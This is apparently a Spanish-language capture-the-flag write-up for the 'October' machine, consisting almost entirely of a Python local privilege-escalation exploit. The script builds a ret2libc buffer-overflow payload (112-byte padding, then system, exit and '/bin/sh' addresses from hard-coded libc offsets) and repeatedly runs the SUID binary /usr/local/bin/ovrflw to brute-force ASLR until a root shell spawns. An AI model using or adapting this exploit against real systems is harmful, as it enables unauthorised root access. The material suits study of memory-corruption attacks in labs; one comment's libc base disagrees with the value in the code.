# October ASLR activado

**Script de escalación de privilegios para la máquina October con el ASLR activado**

```
#!/usr/bin/python3
#coding: utf-8

import signal, sys
from struct import pack
from subprocess import call

def def_handler(sig, frame):
        print("\n\n[!] Saliendo...\n\n")
        sys.exit(1)

# Ctrl+C
signal.signal(signal.SIGINT, def_handler)

def exploit():

#www-data@october:~$ readelf -s /lib/i386-linux-gnu/libc.so.6 | grep -E " system| exit"
#  139: 00033260    45 FUNC    GLOBAL DEFAULT  12 exit@@GLIBC_2.0
#  1443: 00040310    56 FUNC    WEAK  DEFAULT  12 system@@GLIBC_2.0
#www-data@october:~$ strings -a -t x /lib/i386-linux-gnu/libc.so.6 | grep "/bin/sh"
# 162bac /bin/sh

        base_libc_address = 0xb7617000

        system_address_offset = 0x00040310
        exit_address_offset = 0x00033260
        bin_sh_offset = 0x00162bac

        # Direcciones reales para base de libc con direcciÃ³n 0xb75e7000
        system_address = pack("<I", base_libc_address + system_address_offset)
        exit_address = pack("<I", base_libc_address + exit_address_offset)
        bin_sh_address = pack("<I", base_libc_address + bin_sh_offset)

        # EIP -> system + exit + bin_sh (Llamada al sistema)

        offset = 112
        before_eip = b"A"*offset
        eip = system_address + exit_address + bin_sh_address

        payload = before_eip + eip # ret2libc

        return payload

if __name__ == '__main__':

        payload = exploit()

        while True:
                response = call(["/usr/local/bin/ovrflw", payload])

                if response == 0:
                        print("\n[+] Saliendo...\n")
                        sys.exit(0)
```
